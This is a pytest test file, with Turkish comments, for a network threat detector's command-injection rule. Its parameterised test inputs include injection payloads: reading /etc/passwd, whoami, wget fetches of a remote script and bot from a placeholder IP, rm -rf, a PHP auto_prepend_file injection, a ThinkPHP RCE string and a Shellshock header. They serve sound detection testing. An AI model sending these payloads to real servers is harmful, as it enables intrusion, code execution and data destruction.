# tests/test_command_injection.py
"""Web üzerinden komut çalıştırma denemesi: SEC-CMDI-001."""
import pytest

import config
from modules.app_layer.http import read_http
from modules.models import PacketInfo, ThreatFinding, ThreatSeverity
from modules.threat_detector import ThreatDetector

T0 = 1_700_000_000.0
ATTACKER, SERVER = "203.0.113.5", "192.168.1.80"


def _packet(payload: bytes, offset=0.0, *, src=ATTACKER, dst=SERVER, sport=40000, dport=80, **overrides) -> PacketInfo:
    fields = {
        "id": 1, "epoch_time": T0 + offset, "src_ip": src, "dst_ip": dst, "is_ipv6": ":" in src,
        "network_protocol": "IPv6" if ":" in src else "IPv4", "transport_protocol": "TCP",
        "application_protocol": "HTTP", "length": len(payload) + 54, "src_port": sport, "dst_port": dport,
        "tcp_flags": "PA", "app": read_http(payload),
    }
    return PacketInfo(**(fields | overrides))


def _get(target: str, offset=0.0, *, agent="Mozilla/5.0 (X11; Linux x86_64)", **kwargs) -> PacketInfo:
    return _packet(f"GET {target} HTTP/1.1\r\nHost: a.test\r\nUser-Agent: {agent}\r\n\r\n".encode(), offset, **kwargs)


def _post(body: str, offset=0.0, *, target="/form", **kwargs) -> PacketInfo:
    return _packet(f"POST {target} HTTP/1.1\r\nHost: a.test\r\n\r\n{body}".encode(), offset, **kwargs)


def _reply(status: int, offset: float, *, src=ATTACKER, dst=SERVER, sport=40000) -> PacketInfo:
    """`src` isteği gönderen istemcidir; yanıt ona gider."""
    return _packet(f"HTTP/1.1 {status} X\r\n\r\n".encode(), offset, src=dst, dst=src, sport=80, dport=sport)


ATTEMPT = "/ping?ip=127.0.0.1;cat+/etc/passwd"
SEPARATED, SHORT = "Ayraçla eklenmiş komut", "Ayraçla eklenmiş kısa komut"


def _findings(packets) -> list[ThreatFinding]:
    return [f for f in ThreatDetector().detect(packets) if f.rule_id == "SEC-CMDI-001"]


@pytest.mark.parametrize(("target", "technique"), [
    (ATTEMPT, SEPARATED),
    ("/ping?ip=1|whoami", SEPARATED),
    ("/ping?ip=1%26%26/usr/bin/whoami", SEPARATED),
    ("/ping?ip=1;cat${IFS}/etc/passwd", SEPARATED),
    ("/ping?ip=1%0Acat%20/etc/passwd", SEPARATED),
    ("/ping?ip=1%253Bsleep%25205", SEPARATED),
    ("/x?c=$(wget+http://198.51.100.7/a.sh)", SEPARATED),
    ("/x?c=a;cd+/tmp;rm+-rf+*", SEPARATED),
    ("/cgi-bin/x;wget%20198.51.100.7/bot", SEPARATED),
    ("/ping?ip=127.0.0.1;id", SHORT),
    ("/ping?ip=;ls+-la", SHORT),
    ("/x?c=a$(id)", SHORT),
    ("/i.php?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "PHP ayarı ekleme"),
    ("/?s=index/invokefunction&function=call_user_func_array&vars[0]=system", "Çatı açığıyla kod çalıştırma"),
])
def test_command_structures(target, technique):
    [finding] = _findings([_get(target)])

    assert finding.severity is ThreatSeverity.MEDIUM
    assert finding.evidence["attack_techniques"] == [technique]


def test_shellshock_in_user_agent():
    [finding] = _findings([_get("/cgi-bin/s", agent="() { :; }; /bin/bash -c 'id'")])

    assert finding.evidence["attack_techniques"] == ["Shellshock"]


@pytest.mark.parametrize("target", [
    "/s?q=apple;+cat+food", "/s?q=cat+/etc/passwd+nedir", "/api?fields=name;id", "/api?prop=info|id",
    "/s?q=R%26D", "/s?q=salt+%26+more", "/s?a=1&ls=2&id=3", "/x;jsessionid=12AB", "/s?q=a+||+b", "/s?q=sleep+8+hours",
])
def test_ordinary_requests_are_silent(target):
    assert _findings([_get(target), _reply(200, 1)]) == []


def test_indonesian_browser_language_is_silent():
    assert _findings([_get("/", agent="Mozilla/5.0 (Linux; U; Android 2.3; id; GT-S5360) AppleWebKit/533.1")]) == []


@pytest.mark.parametrize("body", [
    '{"script": "cd /srv && curl https://x.test/a.tgz"}',
    '{"comment": "Bunun yerine `cat /etc/hosts` dene"}',
    "text=" + "yazı " * config.WEB_PROSE_WORD_COUNT + ";cat /etc/passwd",
])
def test_documentation_and_build_scripts_are_low(body):
    [finding] = _findings([_post(body), _reply(200, 1)])

    assert finding.severity is ThreatSeverity.LOW


def test_form_body_is_read():
    [finding] = _findings([_post("ip=127.0.0.1%3Bwhoami&Submit=Go")])

    assert finding.severity is ThreatSeverity.MEDIUM


def test_weak_trace_does_not_hide_a_real_attempt():
    weak = _post('{"comment": "Bunun yerine `cat /etc/hosts` dene"}')

    [finding] = _findings([weak, _reply(200, 1), _get(ATTEMPT, 2)])

    assert finding.severity is ThreatSeverity.MEDIUM
    assert finding.evidence["request_count"] == 1


@pytest.mark.parametrize(("status", "severity"), [
    (200, ThreatSeverity.HIGH), (302, ThreatSeverity.MEDIUM), (404, ThreatSeverity.MEDIUM),
    (500, ThreatSeverity.MEDIUM),
])
def test_severity_follows_the_reply(status, severity):
    assert _findings([_get(ATTEMPT), _reply(status, 1)])[0].severity is severity


def test_evidence_is_complete():
    packets = [_get(ATTEMPT), _reply(200, 1), _get("/temiz", 2), _reply(200, 3), _get("/ping?ip=1|whoami", 4)]

    [finding] = _findings(packets)

    assert (finding.source, finding.destination, finding.timestamp) == (ATTACKER, SERVER, T0)
    assert finding.evidence == {
        "request_count": 2, "success_status_count": 1, "response_statuses": ["200 (1 kez)"],
        "attack_techniques": [SEPARATED], "web_hosts": ["a.test"],
        "sampled_requests": ["GET /ping [sorgu] 127.0.0.1;cat /etc/passwd", "GET /ping [sorgu] 1|whoami"],
        "first_seen_epoch": T0, "last_seen_epoch": T0 + 4,
    }
    assert "kanıtlamaz" in finding.description


def test_one_finding_per_pair():
    packets = [_get(ATTEMPT, i, sport=40000 + i) for i in range(50)]
    packets.append(_get(ATTEMPT, 60, dst="192.168.1.81"))

    assert [f.destination for f in _findings(packets)] == [SERVER, "192.168.1.81"]


def test_reply_and_untimed_packets_are_ignored():
    assert _findings([_reply(200, 1)]) == []
    assert _findings([_get(ATTEMPT, epoch_time=0.0)]) == []


def test_ipv6():
    [finding] = _findings([_get(ATTEMPT, src="2001:db8::5", dst="2001:db8::80")])

    assert finding.source == "2001:db8::5"
